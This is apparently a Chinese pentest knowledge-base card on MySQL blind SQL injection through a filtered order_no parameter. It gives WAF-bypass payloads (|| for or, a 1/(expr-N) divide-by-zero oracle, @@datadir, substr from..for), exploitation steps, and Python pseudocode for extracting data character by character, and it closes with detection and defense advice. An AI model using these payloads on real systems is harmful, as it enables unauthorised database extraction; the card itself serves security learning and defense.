---
id: web-generic-sqli-function-blocked-datadir-division-boolean-blind
title: 信息函数被禁时的 MySQL 布尔盲注：@@datadir 系统变量取数 + 1/(expr-N) 除零 oracle + from..for 免逗号
type: scenario
domain: web
path: web/generic/sqli
technique: mysql-function-blocked-datadir-division-boolean-blind
tags:
- sqli
- mysql
- blind
- boolean
- waf-bypass
- division
- datadir
- from-for
- comma-bypass
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: V1044
  verified_at: '2026-12-10T14:51:02+08:00'
  notes: 已对照原文与13张图片核对；单引号闭合、and/or/=被拦后改用||、1/(expr-N)除零oracle、@@datadir取数、substr from for免逗号、Intruder逐字符爆破与图4/5/9/12/13响应一致；dedup_review对比卡差异成立，非同一条链；原文未给产品版本，未填affected_versions符合规则
url: /docs/web/generic/sqli/web-generic-sqli-function-blocked-datadir-division-boolean-blind/
draft: false
kb_aliases:
- '@@datadir 盲注'
- 函数全被禁的盲注
- 除零布尔盲注
- 减号替代等号
- '|| 替代 or 盲注'
- from for 免逗号
---

## 一句话结论

MySQL 注入点同时过滤 `and`/`or`、`=`、逗号并禁用 `user()`/`database()`/`schema()`/`version()` 等函数时，仍可注入：用 `||` 代替 `or`、用 `1/(表达式-N)` 的除零结果做布尔 oracle（表达式等于 N 时除零→无数据，否则返回数据）、用 `@@datadir` 系统变量代替被禁函数取数、用 `substr(x from N for 1)` 代替带逗号的 `substr(x,N,1)`，再用 Burp Intruder 按响应差异逐字符还原出数据库路径。

## 原理

- **为什么 `=` 被禁也能判断**：布尔盲注只需要“条件真/假”映射为可观察差异。把条件写成算术式 `1/(expr - N)`：`expr != N` 时除数非零、表达式为真、查询命中返回数据；`expr == N` 时除零在 MySQL 非严格模式下得到 NULL/告警，WHERE 不成立、返回空。于是“响应有无数据”即真假信号，全程不出现 `=`。
- **为什么 `or`/`and` 被禁也能拼接**：MySQL 的 `||` 与 `or` 等价，`&&` 与 `and` 等价；WAF 只拦单词时可直接替换。
- **为什么函数被禁还能取数**：`@@datadir`、`@@version`、`@@hostname` 等系统变量是变量读取而非函数调用，常不在函数黑名单内；本例用 `@@datadir` 拿数据库数据目录路径，配合仍可用的 `length()`、`substr()`、`ord()` 逐字符还原。即便所有内置函数都被禁，`@@` 变量、`information_schema` 子查询、`LIKE`/比较运算仍可组合出 oracle。
- **为什么逗号被禁还能截取**：MySQL 支持 SQL 标准位置式调用 `SUBSTR(str FROM pos FOR len)`，与 `SUBSTR(str,pos,len)` 等价且不含逗号；`LIMIT n OFFSET m` 同理。
- **URL 编码细节**：上面的空格在请求里写作 `+`（`substr(@@datadir+from+1+for+1)`），`+` 经表单解码即为空格。
- **验证方式**：真/假 payload 的 JSON 响应中 `count`/`list` 或响应体长度不同；Intruder 枚举 ASCII 值（或二分）即可逐个确定字符。原文即靠响应差异爆破出 `@@datadir` 路径。

## 触发条件

- 存在字符串上下文 SQL 注入（原文为单引号闭合，POST 表单参数 `order_no`）。
- WAF/过滤器拦截 `and`/`or`/`=`/逗号及 `user()`、`database()`、`schema()`、`version()` 等常见信息函数。
- `||`、`@@` 变量、`length`/`substr`/`ord` 至少部分可用；或存在其他可替代原语。
- 响应在“命中/为空”时可区分（JSON 数据、条数、长度或状态码）。

## 利用步骤

1. 确认注入闭合：`order_no='` 触发 SQL 报错/500，`order_no=''` 恢复。
2. 建立真/假基线：`'||1/1||'` 返回数据（真），`'||1/0||'` 返回空（假）；若 `or` 未被拦也可先用 `or 1=1` 验证。
3. 长度判断：`'||1/(length(@@datadir)-N)||'`，调整 N 用二分确定 `@@datadir` 长度（等于 N 时为假）。
4. 逐字符提取：`'||1/(ord(substr(@@datadir from 1 for 1))-M)||'`，用 Intruder/bisect 枚举 ASCII 值 M，响应差异命中即字符确定；位置 N 依次递增。
5. 按同样结构替换 `@@datadir` 为其他系统变量或子查询（如 `(select%20table_name%20from%20information_schema.tables%20limit%200,1)`，注意逗号需用 `limit 1 offset 0` 形式），继续提取库表数据。
6. 记录 payload 与响应差异作为证据；把提取脚本化（Intruder/自写脚本）提高效率。

## PoC

```text
# 真/假基线
order_no='||1/1||'                                  -> 返回数据（真）
order_no='||1/0||'                                  -> 空（假）

# 长度判断：@@datadir 长度为 N 时为假
order_no='||1/(length(@@datadir)-300)||'

# 逗号被拦：from..for 替代 substr(x,1,1)
order_no='||1/(ord(substr(@@datadir from 1 for 1))-300)||'

# Intruder: 固定位置，payload=ASCII 候选值(0-127)，按响应长度/条数差异取字符
```

```python
# 伪代码：按响应差异二分/枚举提取
def oracle(pos, mid):
    payload = f"'||1/(ord(substr(@@datadir from {pos} for 1))-{mid})||"
    r = post(order_no=payload)
    return r.json()["body"]["count"] > 0   # 真=字符 ASCII != mid
# 对 mid 二分或遍历 32..126 直到仅一个值使条件为假(除零)
```

## 变体与关联

- 与 [[web-generic-sqli-division-null-boolean-oracle-like-binary]] 的差异：该卡用 `1/(case when 条件 then 1 else 0 end)` 显式布尔化并配合 `like binary`；本卡用 `1/(算术表达式-N)` 让比较结果直接进入除数，不需要 `case when` 与 `=`，且数据源是被禁函数之外的 `@@datadir`。
- 与 [[web-generic-sqli-blind-filter-bypass-functions]] 的差异：该卡汇总 IF/SLEEP/AND/OR 被过滤的替代原语（含 `||`）；本卡是真实接口上的完整组合链，触发条件、闭合方式与取数路径不同。
- 与 [[web-generic-sqli-login-paren-space-mid-from-for-time-blind]] 的差异：该卡用 `mid(...from...for...)` 做时间盲注；本卡用 `substr(...from...for...)` 配合除零布尔 oracle。
- 变体：若 `ord`/`substr` 也被禁，可用 `LIKE`/`BETWEEN`/`REGEXP` 逐位或逐字符比较；若 `@@datadir` 被拦，可换 `@@version_compile_os`、`@@hostname` 等系统变量或 `information_schema` 子查询。
- 关联：与 MySQL 数据目录路径泄露、INTO OUTFILE 写马卡可衔接（拿到 datadir 后可评估写文件路径）。

## 检测与防御

- 检测：请求参数中出现 `||`、`@@`、`substr(...from...for...)`、`1/(` 等特征；同一参数高频变化且响应长度/条数呈二分或枚举规律；WAF 日志中被拦 payload 与放行 payload 的模式差异。
- 防御：参数化查询/预编译，杜绝拼接；WAF 规则覆盖 `||`、`&&`、`@@` 系统变量、`from...for` 语法与除零型条件；错误回显关闭（避免 1064 等信息辅助）；最小权限数据库账号，禁用 FILE 权限降低后续写文件风险。
